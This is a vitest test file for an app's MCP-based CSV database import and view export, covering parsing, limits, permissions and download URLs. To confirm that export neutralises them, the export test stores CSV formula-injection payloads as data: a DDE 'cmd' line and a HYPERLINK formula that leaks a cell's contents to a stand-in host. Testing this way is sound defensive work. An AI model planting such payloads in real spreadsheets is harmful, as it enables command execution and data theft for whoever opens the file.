import { afterEach, beforeEach, describe, expect, it } from "vitest";
import type { FastifyInstance } from "fastify";
import { eq } from "drizzle-orm";
import { Client as McpClient } from "@modelcontextprotocol/sdk/client/index.js";
import { StreamableHTTPClientTransport } from "@modelcontextprotocol/sdk/client/streamableHttp.js";
import type { DatabaseProperty } from "@whispmind/shared";
import { isOutside } from "../src/ai-outside.js";
import { auditEvents, users } from "../src/db/schema.js";
import { parseCsv } from "../src/import.js";
import { Client, inviteUser, makeApp, setupAdmin } from "./helpers.js";

/** A CSV file into a database that is there, and a view out as one. */
let app: FastifyInstance;
let boris: Client;
let hotel: string;
let other: string;
let base: string;

beforeEach(async () => {
  app = await makeApp();
  boris = await setupAdmin(app);
  hotel = ok(await boris.post("/api/workspaces", { name: "Hotel" })).workspace.id;
  other = ok(await boris.post("/api/workspaces", { name: "Other" })).workspace.id;
  base = await app.listen({ port: 0, host: "127.0.0.1" });
});
afterEach(async () => {
  await app.close();
});

const ok = (res: { statusCode: number; body: string; json(): any }) => {
  if (res.statusCode >= 300) throw new Error(`${res.statusCode} ${res.body}`);
  return res.json();
};
/** The tools of a token; one that refuses throws what it said. */
async function agent(workspaceIds = [hotel], { readOnly = false, owner = boris } = {}) {
  const { token, apiToken } = ok(await owner.post("/api/tokens", { name: "Agent", workspaceIds, readOnly, expiresInDays: null })) as { token: string; apiToken: { id: string } };
  const client = new McpClient({ name: "test", version: "1.0.0" });
  await client.connect(new StreamableHTTPClientTransport(new URL(`${base}/mcp`), { requestInit: { headers: { authorization: `Bearer ${token}` } } }));
  const tool = async (name: string, args: Record<string, unknown> = {}): Promise<any> => {
    const { isError, content } = (await client.callTool({ name, arguments: args })) as unknown as { isError?: boolean; content: { text: string }[] };
    if (isError) throw new Error(content[0]!.text);
    return JSON.parse(content[0]!.text);
  };
  return Object.assign(tool, { tokenId: apiToken.id });
}
type Tool = Awaited<ReturnType<typeof agent>>;
const refused = (call: Promise<unknown>) => call.then(() => "not refused", (err: Error) => err.message);
const local = (url: string) => url.replace("http://localhost:3000", base);
/** Sends a file to a page the way a client does that doesn't put it into the chat. */
async function upload(tool: Tool, pageId: string, name: string, bytes: Buffer): Promise<string> {
  const { url } = await tool("create_upload_url", { pageId });
  const form = new FormData();
  form.append("file", new Blob([new Uint8Array(bytes)]), name);
  const res = await fetch(local(url), { method: "POST", body: form });
  if (!res.ok) throw new Error(await res.text());
  return ((await res.json()) as { attachment: { id: string } }).attachment.id;
}
const expenses = async (tool: Tool) =>
  (await tool("create_database", { spaceId: hotel, title: "Expenses", columns: [{ name: "Date", type: "date" }, { name: "Amount", type: "currency" }, { name: "Kind", type: "select", options: ["Food", "Repairs"] }] })).id as string;
const rowsOf = async (tool: Tool, databaseId: string) => (await tool("query_database", { databaseId, limit: 200 })).rows as { id: string; title: string; values: Record<string, unknown> }[];

const STATEMENT = ["Buchungstag;Empfänger;Betrag;Kind;Saldo", "04.01.2027;Bäckerei;-1.234,56;food;100", "05.01.2027;Dachdecker;-80,00;Roof;20", 'bald;"Müller; Söhne";keiner;;20'].join("\r\n");
const COLUMNS = { Buchungstag: "Date", Empfänger: "Nom", Betrag: "amount" };

describe("a CSV file", () => {
  it("is tried first, and goes into the columns it is said to, with what it couldn't say named", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    const args = { databaseId, csv: STATEMENT, columns: COLUMNS };
    const tried = await tool("import_database", { ...args, dryRun: true });
    expect(tried).toEqual({
      dryRun: true, wouldAdd: 3,
      matchedColumns: { Buchungstag: "Date", Empfänger: "Nom", Betrag: "Amount", Kind: "Kind" },
      leftOutColumns: ["Saldo"], createdColumns: [], createdOptions: {},
      droppedValues: { Date: { count: 1, examples: ["bald"] }, Amount: { count: 1, examples: ["keiner"] }, Kind: { count: 1, examples: ["Roof"] } },
    });
    expect(await rowsOf(tool, databaseId)).toEqual([]);
    const updates = async () => (ok(await boris.get("/api/tokens/activity")).activity as { action: string }[]).filter(({ action }) => action === "database.update").length;
    const before = await updates();
    await tool("import_database", { ...args, dryRun: true });
    expect(await updates()).toBe(before);

    const done = await tool("import_database", args);
    expect(await updates()).toBe(before + 1);
    expect(done).toMatchObject({ added: 3, leftOutColumns: ["Saldo"], rowIds: [expect.any(String), expect.any(String), expect.any(String)] });
    const rows = await rowsOf(tool, databaseId);
    expect(rows.map(({ id, title, values }) => [id, title, (values.Date as { start: string } | undefined)?.start, values.Amount, values.Kind])).toEqual([
      [done.rowIds[0], "Bäckerei", "2027-01-04", -1234.56, "Food"],
      [done.rowIds[1], "Dachdecker", "2027-01-05", -80, undefined],
      [done.rowIds[2], "Müller; Söhne", undefined, undefined, undefined],
    ]);
    // What it brought is text from outside, and the columns are what they were.
    expect(isOutside(app.db, done.rowIds[0])).toBe(true);
    expect((await tool("get_database", { databaseId })).columns.map((c: { name: string; options?: string[] }) => [c.name, c.options])).toEqual([["Nom", undefined], ["Date", undefined], ["Amount", undefined], ["Kind", ["Food", "Repairs"]]]);
    expect((await tool("trash_page", { pageIds: done.rowIds })).trashed).toHaveLength(3);
  });

  it("is taken as banks send it: with lines above the headers, short years, and days there aren't", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    const csv = ['"Girokonto";"DE00 0000"', "", '"Kontostand vom 05.01.2027:";"100,00 EUR"', '"Buchungstag";"Empfänger";"Betrag"', '"31.12.26";"Bäckerei";"-12,40"', '"31.02.2027";"Dachdecker";"-80,00"', '"01/13/2027";"Gast";"5"'].join("\n");
    const named = await tool("import_database", { databaseId, csv, columns: COLUMNS });
    expect(named).toMatchObject({ added: 3, linesAbove: 3, matchedColumns: { Buchungstag: "Date", Empfänger: "Nom", Betrag: "Amount" }, leftOutColumns: [], droppedValues: { Date: { count: 2, examples: ["31.02.2027", "01/13/2027"] } } });
    expect((await rowsOf(tool, databaseId)).map(({ title, values }) => [title, (values.Date as { start: string } | undefined)?.start, values.Amount])).toEqual([["Bäckerei", "2026-12-31", -12.4], ["Dachdecker", undefined, -80], ["Gast", undefined, 5]]);
    // Without a word about the headers, the first line has them.
    const plain = await tool("import_database", { databaseId, csv, dryRun: true });
    expect(plain).toMatchObject({ wouldAdd: 5, matchedColumns: { Girokonto: "Nom" }, leftOutColumns: ["DE00 0000"] });
    expect(plain).not.toHaveProperty("linesAbove");
  });

  it("makes columns and choices only when it is asked to, and says which", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    const done = await tool("import_database", { databaseId, csv: STATEMENT, columns: COLUMNS, createColumns: true, createOptions: true });
    expect(done).toMatchObject({ createdColumns: ["Saldo"], createdOptions: { Kind: ["Roof"] }, leftOutColumns: [] });
    expect((await rowsOf(tool, databaseId))[1]!.values).toMatchObject({ Kind: "Roof", Saldo: 20 });
    expect(await refused(tool("import_database", { databaseId, csv: STATEMENT, columns: { Betrag: "Sum" } }))).toContain('"Amount"');
    // Signs between thousands are left out only where they can't be anything else.
    const numbers = await tool("import_database", { databaseId, csv: 'Nom,Amount\nA,"1,234.50"\nB,"1.234.567,8 €"\nC,"12.5, 13"\nD,1.234' });
    expect(numbers.droppedValues).toEqual({ Amount: { count: 1, examples: ["12.5, 13"] } });
    expect((await rowsOf(tool, databaseId)).slice(-4).map(({ values }) => values.Amount)).toEqual([1234.5, 1234567.8, undefined, 1.234]);
  });

  it("comes as an attached file too, in the signs of an older spreadsheet, and only when it is one", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    const { id: page } = await tool("create_page", { spaceId: hotel, title: "Files" });
    const attachmentId = await upload(tool, page, "statement.csv", Buffer.from(STATEMENT, "latin1"));
    expect(await tool("import_database", { databaseId, attachmentId, columns: COLUMNS })).toMatchObject({ added: 3, matchedColumns: { Empfänger: "Nom" } });
    expect((await rowsOf(tool, databaseId)).map(({ title }) => title)).toEqual(["Bäckerei", "Dachdecker", "Müller; Söhne"]);
    const picture = await upload(tool, page, "picture.csv", Buffer.from("89504e470d0a1a0a0000000d494844520a00", "hex"));
    const binary = await upload(tool, page, "sheet.csv", Buffer.from([80, 75, 3, 4, 0, 0, 10, 65, 0]));
    for (const one of [picture, binary]) expect(await refused(tool("import_database", { databaseId, attachmentId: one }))).not.toBe("not refused");
    const large = await upload(tool, page, "large.csv", Buffer.alloc(5 * 1024 * 1024 + 1, "a\n"));
    expect(await refused(tool("import_database", { databaseId, attachmentId: large }))).toContain("max 5 MB");
    // A file of a page out of reach isn't there.
    const far = await agent([other]);
    const { id: secret } = await far("create_page", { spaceId: other, title: "Secret" });
    expect(await refused(tool("import_database", { databaseId, attachmentId: await upload(far, secret, "s.csv", Buffer.from("a\nb")) }))).toContain("Not found");
  });

  it("keeps to the rights on the database, its lock and its values that must not repeat", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    const properties = (await tool("get_database_schema", { databaseId })).properties as DatabaseProperty[];
    await tool("create_database_property", { databaseId, name: "Number", type: "text" });
    const number = ((await tool("get_database_schema", { databaseId })).properties as DatabaseProperty[]).find((p) => !properties.some(({ id }) => id === p.id))!;
    await tool("set_database_unique_constraints", { databaseId, constraints: [{ propertyIds: [number.id] }] });
    const twice = { databaseId, csv: "Nom,Number\nA,1\nB,1" };
    for (const dryRun of [true, false]) expect(await refused(tool("import_database", { ...twice, dryRun }))).not.toBe("not refused");
    expect(await rowsOf(tool, databaseId)).toEqual([]);
    const once = { databaseId, csv: "Nom,Number\nA,1" };
    const mia = await inviteUser(app, boris, { name: "Mia Berger", email: "mia@example.com", password: "password-of-mia" });
    ok(await boris.put(`/api/workspaces/${hotel}/members`, { userId: await mia.id(), role: "viewer" }));
    expect(await refused((await agent([hotel], { owner: mia }))("import_database", once))).not.toBe("not refused");
    expect(await refused((await agent([other]))("import_database", once))).toContain("Not found");
    ok(await boris.patch(`/api/pages/${databaseId}`, { locked: true }));
    expect(await refused(tool("import_database", once))).toContain("locked");
    for (const wrong of [{ databaseId }, { ...once, attachmentId: "x" }, { ...once, spaceId: hotel }, { csv: once.csv, spaceId: hotel }, { attachmentId: "x" }]) expect(await refused(tool("import_database", wrong))).toMatch(/Give|Leave/);
  });

  it("is answered in few words, whatever it holds, and read in no time", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    await tool("create_database_property", { databaseId, name: "Labels", type: "multi_select" });
    const { id: page } = await tool("create_page", { spaceId: hotel, title: "Files" });
    const tried = async (text: string, more: object = {}) => {
      const answer = await tool("import_database", { databaseId, attachmentId: await upload(tool, page, "a.csv", Buffer.from(text)), dryRun: true, ...more });
      expect(JSON.stringify(answer).length).toBeLessThan(150_000);
      return answer;
    };
    expect((await tried(`${"t".repeat(1_000_000)},${"h".repeat(1_000_000)}\na,b`)).leftOutColumns).toEqual(["h".repeat(200)]);
    const headers = await tried(`Nom,${Array.from({ length: 900 }, (_, i) => `${i}${"h".repeat(1_000)}`).join(",")}\na,b`);
    expect(headers.leftOutColumnsCut).toBe(`Only the first ${headers.leftOutColumns.length} of 900 are listed.`);
    const choices = Array.from({ length: 3_000 }, (_, i) => `choice ${i}`);
    const { createdOptions } = await tried(`Nom,Labels\na,"${choices.join(",")}"`, { createOptions: true });
    expect([createdOptions.Labels, createdOptions.LabelsCut]).toEqual([choices.slice(0, 1_000), "Only the first 1000 of 3000 are listed."]);
    // Signs that nobody sees aren't handed on.
    expect(await tried("Nom,Sec\u200bret\u{E0041}\na,b")).toMatchObject({ leftOutColumns: ["Secret"] });
    const began = performance.now();
    expect((await tried(`Nom,Date\na,"2027${" ".repeat(150_000)}x"`)).droppedValues.Date.count).toBe(1);
    await tried(`Nom,New\n${`a,"2027-01-01${" ".repeat(15_000)}x"\n`.repeat(100)}`, { createColumns: true });
    expect(performance.now() - began).toBeLessThan(4_000);
  });

  it("gives a column no more new choices than it has rows, or nothing of it is taken", async () => {
    const tool = await agent();
    const { id: databaseId } = await tool("create_database", { spaceId: hotel, title: "Labels", columns: [{ name: "Label", type: "multi_select" }] });
    const csv = (rows: number, each: number) => ["Name,Label", ...Array.from({ length: rows }, (_, i) => `Row,"${Array.from({ length: each }, (_, k) => `l${i * each + k}`).join(",")}"`)].join("\n");
    expect(await refused(tool("import_database", { databaseId, csv: csv(51, 100), createOptions: true }))).toMatch(/^“Label” would get more than 5,?000 new choices/);
    // In the app, which makes the choices by itself, as well.
    const inApp = await boris.post(`/api/databases/${databaseId}/import`, { csv: csv(51, 100) });
    expect([inApp.statusCode, inApp.json().error]).toEqual([400, "too_many_options"]);
    expect(await rowsOf(tool, databaseId)).toEqual([]);
    expect(await tool("import_database", { databaseId, csv: csv(50, 100), createOptions: true })).toMatchObject({ added: 50 });
  });

  it("finds people only among those the person knows", async () => {
    const mia = await inviteUser(app, boris, { name: "Mia Berger", email: "mia@example.com", password: "password-of-mia" });
    await inviteUser(app, boris, { name: "Theo Stern", email: "theo@example.com", password: "password-of-theo" });
    ok(await boris.put(`/api/workspaces/${hotel}/members`, { userId: await mia.id(), role: "editor" }));
    const tool = await agent([hotel], { owner: mia });
    const { id: databaseId } = await tool("create_database", { spaceId: hotel, title: "Shifts", columns: [{ name: "Who", type: "person" }] });
    const done = await tool("import_database", { databaseId, csv: "Nom,Who\nEarly,mia berger\nLate,theo@example.com" });
    expect(done.droppedValues).toEqual({ Who: { count: 1, examples: ["theo@example.com"] } });
    expect((await rowsOf(tool, databaseId)).map(({ values }) => values.Who)).toEqual([["Mia Berger"], undefined]);
    // An administrator knows everybody, and their agent only the people of its spaces, as where it names one in a row.
    const own = await (await agent())("import_database", { databaseId, csv: "Nom,Who\nEarly,mia berger\nLate,theo@example.com" });
    expect(own.droppedValues).toEqual(done.droppedValues);
    expect(await refused((await agent())("add_database_row", { databaseId, values: { Who: ["Theo Stern"] } }))).toContain("No user named");
    ok(await boris.post(`/api/databases/${databaseId}/import`, { csv: "Nom,Who\nLate,theo@example.com" }));
    expect(ok(await boris.get(`/api/databases/${databaseId}`)).database.people).toMatchObject({ [await mia.id()]: "Mia Berger" });
  });

  it("is answered in the app as it was", async () => {
    const databaseId = await expenses(await agent());
    expect(ok(await boris.post(`/api/databases/${databaseId}/import`, { csv: "Nom,Kind,New\nA,Roof,x" }))).toEqual({ imported: 1, createdColumns: ["New"], ignoredColumns: [] });
  });
});

describe("a view as a file", () => {
  it("is had from an address that gives it once, with computed columns worked out", async () => {
    const tool = await agent();
    const databaseId = await expenses(tool);
    await tool("create_database_property", { databaseId, name: "Twice", type: "formula", config: { expression: 'prop("Amount") * 2' } });
    await tool("create_database_property", { databaseId, name: "Paid", type: "checkbox" });
    await tool("add_database_rows", { databaseId, items: [{ values: { Nom: "Roof", Amount: 80.5, Kind: "Repairs", Paid: true } }, { values: { Nom: "Bread", Amount: 3, Kind: "Food" } }] });
    const { properties } = (await tool("get_database_schema", { databaseId })) as { properties: DatabaseProperty[] };
    const idOf = (name: string) => properties.find((p) => p.name === name)!.id;
    const view = await tool("create_database_view", { databaseId, name: "Repairs", type: "table", config: { filters: [{ propertyId: idOf("Kind"), operator: "is", value: "Repairs" }], columns: properties.map((p) => ({ propertyId: p.id, hidden: ["Date", "Kind"].includes(p.name) })) } });
    app.db.update(users).set({ locale: "de" }).run();
    const load = async (args: object) => {
      const { url, filename } = await tool("create_database_export", { databaseId, ...args });
      const res = await fetch(local(url));
      return { filename, status: res.status, type: res.headers.get("content-type"), name: res.headers.get("content-disposition"), text: await res.text(), url };
    };
    const csv = await load({ format: "csv_semicolon", viewId: view.id });
    expect(csv).toMatchObject({ filename: "Expenses.csv", status: 200, type: "text/csv; charset=utf-8", name: expect.stringContaining("Expenses.csv") });
    expect(parseCsv(csv.text)).toEqual([["Nom", "Amount", "Twice", "Paid"], ["Roof", "80,5", "161", "Ja"]]);
    expect((await fetch(local(csv.url))).status).toBe(404);
    expect(parseCsv((await load({ format: "csv" })).text)).toHaveLength(3);
    const list = await load({ format: "json", viewId: view.id });
    expect([list.filename, JSON.parse(list.text).rows.map((r: { values: unknown }) => r.values)]).toEqual(["Expenses.json", [{ Nom: "Roof", Amount: 80.5, Twice: 161, Paid: true }]]);
    // Without a word, the zip as before, which holds no single view.
    expect((await load({})).filename).toMatch(/\.zip$/);
    expect(await refused(tool("create_database_export", { databaseId, viewId: view.id }))).toContain("csv");
    expect(await refused(tool("create_database_export", { databaseId: await expenses(tool), format: "csv", viewId: view.id }))).toContain("Not found");
    const details = app.db.select({ details: auditEvents.details }).from(auditEvents).where(eq(auditEvents.action, "export.database")).all().map((e) => e.details);
    expect(details).toContainEqual({ via: "download address", format: "csv_semicolon" });
    expect(await (await agent([hotel], { readOnly: true }))("create_database_export", { databaseId, format: "csv" })).toHaveProperty("url");
    // Deleted meanwhile, the view doesn't become the whole database.
    const { url } = await tool("create_database_export", { databaseId, format: "csv", viewId: view.id });
    await tool("delete_database_view", { databaseId, viewId: view.id });
    expect((await fetch(local(url))).status).toBe(404);
  });

  it("holds no formula but text for a spreadsheet, and comes back as it was", async () => {
    const tool = await agent();
    const databaseId = (await tool("create_database", { spaceId: hotel, title: "Answers", columns: [{ name: "=1+1", type: "text" }, { name: "Sum", type: "number" }, { name: "Kind", type: "select", options: ["@home"] }] })).id as string;
    const texts = ['=HYPERLINK("https://example.org/?"&A1)', "+1+cmd|' /C calc'!A0", "-2+A1", "- towels", "a =1", "'=1", "''-x", "'tis", "@SUM(A1)", "-12", "+49 30 1234-5", "a = b"];
    await tool("add_database_rows", { databaseId, items: texts.map((text, i) => ({ values: { Nom: text, "=1+1": text, Sum: -i - 0.5, Kind: "@home" } })) });
    const rows = async () => (await rowsOf(tool, databaseId)).map(({ title, values }) => [title, values["=1+1"], values.Sum, values.Kind]);
    const before = await rows();
    for (const [format, comma] of [["csv", "."], ["csv_semicolon", ","]] as const) {
      const csv = await (await fetch(local((await tool("create_database_export", { databaseId, format })).url))).text();
      const [header, ...lines] = parseCsv(csv) as [string[], ...string[][]];
      expect(header).toEqual(["Nom", "'=1+1", "Sum", "Kind"]);
      expect(lines.map(([name]) => name)).toEqual([...texts.slice(0, 4).map((text) => `'${text}`), "a =1", "''=1", "'''-x", "'tis", "'@SUM(A1)", "-12", "+49 30 1234-5", "a = b"]);
      expect(lines[0]).toEqual([`'${texts[0]}`, `'${texts[0]}`, `-0${comma}5`, "'@home"]);
      await tool("trash_page", { pageIds: (await rowsOf(tool, databaseId)).map(({ id }) => id), confirm: true });
      expect(await tool("import_database", { databaseId, csv })).toMatchObject({ added: texts.length, leftOutColumns: [], droppedValues: {} });
      expect(await rows()).toEqual(before);
    }
  });

  it("holds no more than the connection reaches, and ends with it", async () => {
    const all = await agent([hotel, other]);
    const secret = (await all("create_database", { spaceId: other, title: "Guests" })).id as string;
    const { id: guest } = await all("add_database_row", { databaseId: secret, values: { Nom: "A secret name" } });
    const databaseId = await expenses(all);
    await all("create_database_property", { databaseId, name: "Guest", type: "relation", config: { databaseId: secret } });
    await all("add_database_row", { databaseId, values: { Nom: "Roof", Guest: [guest] } });
    const narrow = await agent();
    const textOf = async (tool: Tool, format: string) => (await fetch(local((await tool("create_database_export", { databaseId, format })).url))).text();
    expect(await textOf(all, "csv")).toContain("A secret name");
    for (const format of ["csv", "json"]) expect(await textOf(narrow, format)).not.toContain("A secret name");
    const { url } = await narrow("create_database_export", { databaseId, format: "csv" });
    ok(await boris.delete(`/api/tokens/${narrow.tokenId}`));
    expect((await fetch(local(url))).status).toBe(404);
  });
});
